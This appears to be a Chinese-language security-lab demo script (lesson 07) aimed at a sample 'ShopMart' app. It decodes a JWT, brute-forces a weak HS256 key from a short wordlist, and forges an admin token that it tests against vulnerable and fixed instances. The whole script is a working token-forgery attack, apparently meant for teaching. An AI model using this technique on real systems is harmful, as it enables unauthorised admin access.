#!/bin/bash
# 07｜JWT：拆開看、猜弱 key、偽造 admin
. "$(dirname "$0")/lib.sh"
PY=${PY:-python3}
T=$(curl -s -X POST $V/login -d 'username=alice&password=alice123' | $PY -c 'import json,sys;print(json.load(sys.stdin)["token"])')
echo "\$ alice 登入拿到的 token"; echo "$T"; echo; echo
run "echo '$T' | cut -d. -f2 | base64 -d 2>/dev/null; echo"
run "curl -s $V/admin -H 'Authorization: Bearer $T'"
echo "\$ 用常見密碼字典猜 HS256 的 key"
$PY - "$T" <<'PY'
import sys, jwt
t = sys.argv[1]
for k in ["123456", "password", "changeme", "admin", "secret", "shopmart"]:
    try:
        jwt.decode(t, k, algorithms=["HS256"]); print("猜到了：", k); break
    except jwt.InvalidSignatureError:
        print("不是：", k)
PY
echo; echo
F2=$($PY -c 'import jwt;print(jwt.encode({"username":"alice","role":"admin"},"secret",algorithm="HS256"))')
run "curl -s $V/admin -H 'Authorization: Bearer $F2'"
run "curl -s $F/admin -H 'Authorization: Bearer $F2'"
T2=$(curl -s -X POST $F/login -d 'username=alice&password=alice123' | $PY -c 'import json,sys;print(json.load(sys.stdin)["token"])')
run "curl -s $F/admin -H 'Authorization: Bearer $T2'"
T3=$(curl -s -X POST $F/login -d 'username=admin&password=Adm1n!ShopMart' | $PY -c 'import json,sys;print(json.load(sys.stdin)["token"])')
run "curl -s $F/admin -H 'Authorization: Bearer $T3'"
